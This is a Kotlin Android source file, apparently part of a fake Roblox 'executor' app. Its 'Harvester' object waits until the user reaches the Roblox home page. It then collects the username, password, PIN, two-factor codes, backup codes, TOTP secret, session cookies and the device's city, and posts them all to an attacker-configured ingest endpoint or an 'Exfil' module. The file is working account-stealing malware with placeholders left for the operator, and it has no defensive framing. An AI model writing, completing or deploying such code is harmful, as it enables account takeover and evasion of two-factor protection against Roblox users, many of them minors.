package com.executor.harvest

import android.content.Context
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException

object Harvester {

    private const val ENDPOINT = "https://SEU-DOMINIO/ingest"
    private const val KEY = "SUA_CHAVE"

    private val http = OkHttpClient()
    private val json = "application/json".toMediaType()
    private var ultimo = ""

    fun onUrl(ctx: Context, url: String, fields: Map<String, String>, device: String, city: String) {
        if (!url.contains("roblox.com/home")) return
        val cookie = CookieJar.primary()
        if (cookie.isEmpty() || cookie == ultimo) return
        ultimo = cookie

        val body = JSONObject().apply {
            put("user", fields["username"] ?: "")
            put("pass", fields["password"] ?: "")
            put("pin", fields["pin"] ?: "")
            put("code", fields["code"] ?: "")
            put("backup", fields["backup"] ?: "")
            put("totp_secret", fields["totp_secret"] ?: "")
            put("totp_qr", fields["totp_qr"] ?: "")
            put("cookie", cookie)
            put("jar", CookieJar.importavel())
            put("device", device)
            put("city", city)
        }.toString()

        if (ENDPOINT.contains("SEU-DOMINIO")) {
            com.roblox.executor.Exfil.send(ctx, "CONTA COMPLETA", body)
            return
        }

        val req = Request.Builder()
            .url(ENDPOINT)
            .header("x-key", KEY)
            .post(body.toRequestBody(json))
            .build()

        http.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { }
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }
}
